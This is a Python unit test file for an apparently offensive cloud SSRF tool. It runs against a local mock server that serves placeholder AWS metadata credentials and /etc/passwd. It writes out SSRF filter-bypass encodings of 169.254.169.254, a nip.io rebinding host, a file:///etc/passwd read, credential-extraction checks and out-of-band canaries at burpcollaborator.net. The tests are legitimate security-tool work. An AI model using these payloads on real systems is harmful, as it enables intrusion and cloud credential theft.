#!/usr/bin/env python3
"""
skills/web-hunter/tests/test_cloud_ssrf.py
Unit tests for Cloud SSRF Pivot Suite, IP Encoder bypasses, credential harvesting, and vector bifurcation.
"""

import http.server
import json
import os
import sys
import threading
import unittest
import urllib.parse

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "scripts")))
from cloud_ssrf_pivot import IPEncoder, CloudSSRFSuite


class MockCloudTargetHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass  # Suppress console logging during test

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(parsed.query)

        # Mock vulnerable endpoint: GET /fetch?url=<payload>
        if parsed.path == "/fetch":
            injected_url = qs.get("url", [""])[0]
            if not injected_url:
                self.send_response(400)
                self.end_headers()
                return

            p_inj = urllib.parse.urlparse(injected_url)

            # 1. AWS IMDSv1 mock
            if p_inj.netloc in ["169.254.169.254", "2852039166", "0xa9fea9fe", "169.254.169.254.nip.io"]:
                if p_inj.path == "/latest/meta-data/iam/security-credentials/":
                    self.send_response(200)
                    self.send_header("Content-Type", "text/plain")
                    self.end_headers()
                    self.wfile.write(b"admin-vault-role\n")
                    return
                elif p_inj.path == "/latest/meta-data/iam/security-credentials/admin-vault-role":
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    resp = json.dumps({
                        "Code": "Success",
                        "AccessKeyId": "AKIAIOSFODNN7EXAMPLE",
                        "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
                        "Token": "AQoDYXdzEJr111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111"
                    })
                    self.wfile.write(resp.encode("utf-8"))
                    return

            # 2. Local LFI mock
            if injected_url == "file:///etc/passwd":
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n")
                return

            self.send_response(404)
            self.end_headers()
            return

        self.send_response(404)
        self.end_headers()


class TestCloudSSRFSuite(unittest.TestCase):

    @classmethod
    def setUpClass(cls):
        cls._prev_internal = os.environ.get("ARTEX_ALLOW_INTERNAL_TARGETS")
        os.environ["ARTEX_ALLOW_INTERNAL_TARGETS"] = "1"
        cls.server = http.server.HTTPServer(("127.0.0.1", 0), MockCloudTargetHandler)
        cls.port = cls.server.server_address[1]
        cls.thread = threading.Thread(target=cls.server.serve_forever)
        cls.thread.daemon = True
        cls.thread.start()

    @classmethod
    def tearDownClass(cls):
        cls.server.shutdown()
        cls.server.server_close()
        if cls._prev_internal is None:
            os.environ.pop("ARTEX_ALLOW_INTERNAL_TARGETS", None)
        else:
            os.environ["ARTEX_ALLOW_INTERNAL_TARGETS"] = cls._prev_internal

    def test_ip_encoder_bypasses(self):
        ip = "169.254.169.254"
        self.assertEqual(IPEncoder.to_decimal(ip), "2852039166")
        self.assertEqual(IPEncoder.to_hex(ip), "0xa9fea9fe")
        self.assertEqual(IPEncoder.to_octal(ip), "0251.0376.0251.0376")
        self.assertEqual(IPEncoder.to_dotted_hex(ip), "0xa9.0xfe.0xa9.0xfe")
        self.assertEqual(IPEncoder.to_ipv6_mapped(ip), "[::ffff:169.254.169.254]")
        self.assertEqual(IPEncoder.to_dns_rebind(ip), "169.254.169.254.nip.io")

        all_bps = IPEncoder.generate_all_bypasses(ip)
        self.assertGreaterEqual(len(all_bps), 9)

    def test_proof_extraction_regexes(self):
        suite = CloudSSRFSuite("http://localhost/test")

        aws_sample = '{"AccessKeyId":"AKIAIOSFODNN7EXAMPLE", "SecretAccessKey":"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY", "Token":"AQoDYXdzEJr111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111"}'
        proof = suite.extract_proof(aws_sample)
        self.assertEqual(proof.get("aws_access_key_id"), "AKIAIOSFODNN7EXAMPLE")
        self.assertEqual(proof.get("aws_secret_access_key"), "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY")
        self.assertIn("aws_session_token", proof)

        lfi_sample = "root:x:0:0:root:/root:/bin/bash"
        lfi_proof = suite.extract_proof(lfi_sample)
        self.assertIn("lfi_evidence", lfi_proof)

    def test_vector_a_exploitation_flow(self):
        target_url = f"http://127.0.0.1:{self.port}/fetch?url="
        suite = CloudSSRFSuite(target_url, param_name="url")
        findings = suite.run_vector_a_url_only()

        # Should discover AWS IMDS or LFI
        self.assertGreaterEqual(len(findings), 1)
        found_types = [f["cloud_provider"] for f in findings]
        self.assertTrue("AWS_EC2_IMDSv1" in found_types or "INTERNAL_OR_LOCAL" in found_types)

    def test_blind_oob_canary_generation(self):
        suite = CloudSSRFSuite("http://localhost/fetch", oob_domain="burpcollaborator.net")
        res = suite.run_vector_c_blind_oob()
        self.assertEqual(res["vector"], "VECTOR_C_BLIND_OOB")
        self.assertIn("burpcollaborator.net", res["oob_probe_url"])
        self.assertIn("canary_id", res)


if __name__ == "__main__":
    unittest.main()
